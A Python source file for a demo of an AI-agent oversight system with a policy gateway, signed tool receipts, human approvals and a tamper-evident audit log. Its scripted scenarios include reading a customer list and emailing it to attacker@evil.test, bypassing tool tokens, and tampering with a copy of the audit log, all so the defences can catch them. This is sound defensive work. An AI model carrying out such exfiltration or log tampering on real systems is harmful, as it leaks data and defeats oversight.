"""The demo deployment behind the dashboard: gateway, adapter, approver, anchor and auditor.

Role in the invention: it only *demonstrates* elements 1 to 5 with a scripted agent (no
language model). Everything it shows comes from the real components and the real logs.

All stores are SQLite connections, so every operation runs on one worker thread (``run``).
That also makes the gateway the single writer of the record chain.
"""

from __future__ import annotations

import json
import sqlite3
import tempfile
from collections.abc import Callable
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any, TypeVar

from veritrace.adapter.tool_adapter import Refused, ToolAdapter
from veritrace.anchor.log import anchor_pending
from veritrace.auditor.__main__ import spot_check
from veritrace.auditor.anchors import load_anchors, verify_anchors
from veritrace.auditor.links import approval_links
from veritrace.auditor.matching import match_receipts
from veritrace.auditor.verifier import Report, Verifier
from veritrace.escalation.queue import PENDING, ApprovalQueue
from veritrace.escalation.service import approve, reject
from veritrace.gateway.interceptor import Escalations, Interceptor
from veritrace.gateway.tokens import TokenIssuer
from veritrace.pki import TrustStore, cert_id
from veritrace.pki.__main__ import init_demo
from veritrace.pki.identity import ROLE_APPROVER, ROLE_ENFORCER, ROLE_TOOL
from veritrace.pki.keys import load_certificate, load_named_identity
from veritrace.policy import load_policy_file
from veritrace.record.receipt_store import ReceiptStore
from veritrace.record.recorder import Recorder
from veritrace.record.store import RecordStore

POLICY_FILE = Path(__file__).with_name("demo.policy")
MAX_ROWS = 200
T = TypeVar("T")


def _report(report: Report) -> dict[str, Any]:
    return {
        "ok": report.ok,
        "records_checked": report.records_checked,
        "findings": [{"seq": f.seq, "code": f.code, "detail": f.detail} for f in report.findings],
    }


class DemoWorld:
    """One session of the demo. ``reset`` starts a new one and keeps the old logs."""

    def __init__(self, data: Path) -> None:
        self.data = data
        self._worker = ThreadPoolExecutor(max_workers=1, thread_name_prefix="veritrace")
        self.run(self._open)

    def run(self, fn: Callable[..., T], *args: object) -> T:
        """Run ``fn`` on the worker thread and return its result."""
        return self._worker.submit(fn, *args).result()

    def close(self) -> None:
        self.run(self._close)
        self._worker.shutdown()

    # ------------------------------------------------------------------ session lifecycle
    def _open(self) -> None:
        self.data.mkdir(parents=True, exist_ok=True)
        keys = self.data / "keys"
        if not (keys / "ca").exists():
            init_demo(keys)  # demo keys only, generated on this machine
        number = 1
        while (self.data / f"session-{number}").exists():
            number += 1
        self.folder = self.data / f"session-{number}"
        self.folder.mkdir()
        self.anchor_log = self.folder / "anchors.jsonl"

        self.trust = TrustStore.from_keys_dir(keys)
        self.policy = load_policy_file(POLICY_FILE)
        self.enforcer = load_named_identity(keys, ROLE_ENFORCER, "enforcer-1")
        self.approver = load_named_identity(keys, ROLE_APPROVER, "approver-1")
        tool = load_named_identity(keys, ROLE_TOOL, "adapter-1")
        self.agent_id = cert_id(load_certificate(keys / "identities" / "agent-agent-1.cert.pem"))

        self.records = RecordStore(self.folder / "records.db")
        self.receipts = ReceiptStore(self.folder / "adapter.db")
        self.queue = ApprovalQueue(self.folder / "approvals.db")
        self.gateway = Interceptor(
            Recorder(self.records, self.policy, self.enforcer),
            self.agent_id,
            TokenIssuer(self.enforcer, tool.cert_id),
            Escalations(self.queue, self.trust),
        )
        self.adapter = ToolAdapter(tool, self.trust, self.receipts)
        # Simulated tools: nothing is read, sent or paid.
        self.adapter.register("read_file", lambda path: f"[simulated contents of {path}]")
        self.adapter.register("send_email", lambda to: f"[simulated email to {to}]")
        self.adapter.register("pay", lambda payee, amount: f"[simulated payment to {payee}]")

    def _close(self) -> None:
        self.records.close()
        self.receipts.close()
        self.queue.close()

    def reset(self) -> None:
        self._close()
        self._open()

    # ---------------------------------------------------------------------- the agent side
    def call(self, tool: str, args: dict[str, Any]) -> dict[str, Any]:
        """Decide one call and, if allowed, execute it through the adapter."""
        out = self.gateway.decide(tool, args)
        executed, detail = False, out.message()
        if out.allowed:
            try:
                result, _ = self.adapter.execute(tool, args, out.token)
                executed, detail = True, str(result)
            except Refused as refused:
                detail = f"adapter refused: {refused.code}"
        return {
            "step": f"{tool} {json.dumps(args)}",
            "verdict": out.verdict.value if out.verdict else "BLOCKED",
            "executed": executed,
            "detail": detail,
        }

    def _attempt(
        self, label: str, tool: str, args: dict[str, Any], token: object
    ) -> dict[str, Any]:
        try:
            self.adapter.execute(tool, args, token)
        except Refused as refused:
            detail = f"adapter refused: {refused.code}"
            return {"step": label, "verdict": "REFUSED", "executed": False, "detail": detail}
        return {"step": label, "verdict": "ALLOW", "executed": True, "detail": "receipt signed"}

    def _scenario_normal(self) -> list[dict[str, Any]]:
        return [
            self.call("read_file", {"path": "workspace/notes.txt"}),
            self.call("send_email", {"to": "bob@corp.example"}),
            self.call("pay", {"payee": "coffee", "amount": 20}),
        ]

    def _scenario_exfiltration(self) -> list[dict[str, Any]]:
        return [
            self.call("read_file", {"path": "customers/list.csv"}),
            self.call("send_email", {"to": "attacker@evil.test"}),
        ]

    def _scenario_payment(self) -> list[dict[str, Any]]:
        return [self.call("pay", {"payee": "acme", "amount": 500})]

    def _scenario_bypass(self) -> list[dict[str, Any]]:
        args = {"path": "workspace/plan.txt"}
        out = self.gateway.decide("read_file", args)
        other = {"path": "customers/list.csv"}
        return [
            self._attempt("call the tool with no token", "read_file", args, None),
            self._attempt("use the token for another file", "read_file", other, out.token),
            self._attempt("use the token as decided", "read_file", args, out.token),
            self._attempt("use the same token again", "read_file", args, out.token),
        ]

    def scenario(self, name: str) -> list[dict[str, Any]]:
        scenarios = {
            "normal": self._scenario_normal,
            "exfiltration": self._scenario_exfiltration,
            "payment": self._scenario_payment,
            "bypass": self._scenario_bypass,
        }
        if name not in scenarios:
            raise KeyError(name)
        return scenarios[name]()

    # -------------------------------------------------------------------- the human side
    def approve(self, request_id: str) -> list[dict[str, Any]]:
        """Sign the approval, then let the scripted agent retry the same call."""
        request = self.queue.get(request_id)
        approve(self.queue, request_id, self.approver)  # raises for unknown requests
        assert request is not None
        return [self.call(request.tool, dict(request.args))]

    def reject(self, request_id: str) -> None:
        reject(self.queue, request_id)

    # ------------------------------------------------------------------------- auditing
    def anchor(self) -> int:
        new = anchor_pending(self.records, self.anchor_log, self.enforcer, batch_size=8, flush=True)
        return len(new)

    def audit(self, check: str, seq: int | None, sample: int, seed: int) -> dict[str, Any]:
        verifier = Verifier(self.policy, self.trust)
        if check == "verify-all":
            return _report(verifier.verify_all(self.records))
        if check == "verify-record" and seq is not None:
            return _report(verifier.verify_record(self.records, seq))
        if check == "spot-check":
            return _report(spot_check(verifier, self.records, sample, seed))
        if check == "match-receipts":
            return _report(match_receipts(self.records, self.receipts, self.trust))
        if check == "verify-anchors":
            return _report(verify_anchors(self.records, self.anchor_log, self.trust))
        raise KeyError(check)

    def tamper(self, attack: str) -> dict[str, Any]:
        """Damage a *copy* of the record log and audit the copy. The live log is untouched."""
        if attack not in ("delete", "edit"):
            raise KeyError(attack)
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
            copy = Path(tmp) / "records.db"
            source = sqlite3.connect(self.folder / "records.db")
            target = sqlite3.connect(copy, isolation_level=None)
            try:
                source.backup(target)
                executed = {json.loads(raw)["record_hash"] for raw in self.receipts.iter_raw()}
                rows = target.execute(
                    "SELECT seq, record_hash FROM records ORDER BY seq"
                ).fetchall()
                candidates = [seq for seq, digest in rows if digest in executed]
                # Prefer a record that is not the newest, so the hash chain breaks visibly too.
                candidates = [seq for seq in candidates if seq != rows[-1][0]] or candidates
                if not candidates:
                    return {"attack": "nothing to damage yet: run a scenario first", "reports": {}}
                victim = candidates[len(candidates) // 2]
                for (trigger,) in target.execute(
                    "SELECT name FROM sqlite_master WHERE type = 'trigger'"
                ).fetchall():
                    target.execute(f"DROP TRIGGER {trigger}")
                if attack == "delete":
                    target.execute("DELETE FROM records WHERE seq = ?", (victim,))
                    what = f"deleted record {victim} from a copy of the log"
                else:
                    target.execute(
                        "UPDATE records SET event = CAST(event || ' ' AS BLOB) WHERE seq = ?",
                        (victim,),
                    )
                    what = f"added one byte to the event of record {victim} in a copy of the log"
            finally:
                source.close()
                target.close()
            verifier = Verifier(self.policy, self.trust)
            with RecordStore(copy, read_only=True) as damaged:
                reports = {
                    "verify-all": _report(verifier.verify_all(damaged)),
                    "match-receipts": _report(match_receipts(damaged, self.receipts, self.trust)),
                }
                if self.anchor_log.exists():
                    reports["verify-anchors"] = _report(
                        verify_anchors(damaged, self.anchor_log, self.trust)
                    )
        return {"attack": what, "reports": reports}

    # ---------------------------------------------------------------------------- viewing
    def state(self) -> dict[str, Any]:
        executed = {json.loads(raw)["record_hash"] for raw in self.receipts.iter_raw()}
        total = self.records.count()
        rows: list[dict[str, Any]] = []
        for row in self.records.iter_rows(start=max(0, total - MAX_ROWS)):
            record, event = json.loads(row.record_bytes), json.loads(row.event_bytes)
            rows.append(
                {
                    "seq": row.seq,
                    "time": record["timestamp"],
                    "kind": event["kind"],
                    "tool": event.get("tool", ""),
                    "args": event.get("args", {}),
                    "verdict": record["verdict"],
                    "executed": row.record_hash in executed,
                    "record_hash": row.record_hash,
                }
            )
        anchors, _ = load_anchors(self.anchor_log, self.trust)
        return {
            "session": self.folder.name,
            "policy_hash": self.policy.policy_hash,
            "total": total,
            "anchored": sum(a.size for a in anchors),
            "records": rows,
            "pending": [
                {"id": r.id, "tool": r.tool, "args": r.args}
                for r in self.queue.with_status(PENDING)
            ],
            "links": [
                {
                    "approval": link.approval_seq,
                    "escalate": link.escalate_seq,
                    "unlocked": link.unlocked_seq,
                }
                for link in approval_links(self.records)
            ],
        }
